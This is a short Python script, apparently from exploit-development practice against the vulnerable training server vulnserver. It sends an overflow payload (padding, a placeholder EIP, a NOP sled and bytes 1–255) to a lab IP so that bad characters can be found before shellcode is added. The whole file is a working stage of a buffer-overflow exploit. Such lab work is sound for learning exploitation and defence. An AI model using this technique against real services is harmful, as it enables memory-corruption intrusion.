#!/usr/bin/env python3
import socket

TARGET_IP   = "10.10.4.64"  # CHANGE
TARGET_PORT = 9999

OFFSET_EIP  = 152          # CHANGE: from overwrite.py
JMP_ESP     = b"BBBB"      # TEMP: just a placeholder while testing bad chars

# Common bytes to test; you can remove known bad ones as you discover them
BADCHAR_TEST = b"".join(bytes([x]) for x in range(1, 256))  # skip \x00 initially if you want

def main():
    padding = b"A" * OFFSET_EIP
    eip     = JMP_ESP
    nop     = b"\x90" * 16

    payload = padding + eip + nop + BADCHAR_TEST

    print(f"[*] Sending payload of length {len(payload)} for badchar analysis...")
    s = socket.socket()
    s.connect((TARGET_IP, TARGET_PORT))
    s.sendall(payload)
    s.close()

    print("[*] After the crash:")
    print("  - Use vulnserver's EBP/ESP memory walk and/or Immunity to view bytes after EIP.")
    print("  - Compare the sequence with BADCHAR_TEST.")
    print("  - Any byte that disappears, becomes 0x00, or is altered is a BAD CHAR.")
    print("  - Remove bad chars from your shellcode set and update BADCHAR_TEST if needed.")

if __name__ == "__main__":
    main()
